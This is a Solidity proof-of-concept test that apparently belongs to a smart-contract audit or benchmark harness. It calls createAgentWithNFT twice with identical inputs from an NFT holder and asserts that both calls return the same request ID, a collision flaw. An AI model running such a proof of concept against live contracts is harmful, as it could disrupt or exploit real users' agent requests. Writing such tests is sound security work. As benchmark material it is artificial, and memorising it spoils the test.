// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address holder = address(0xBEEF);
        nft.mint(holder, 1);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "base64Proposal";
        string memory url = "https://app.crestal.network";

        vm.startPrank(holder);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, address(0), url, 1);

        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid,
                prop,
                address(0),
                url,
                1
            )
        );
        vm.stopPrank();

        assertTrue(ok, "second createAgentWithNFT should succeed for collision");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID collision");
    }
}
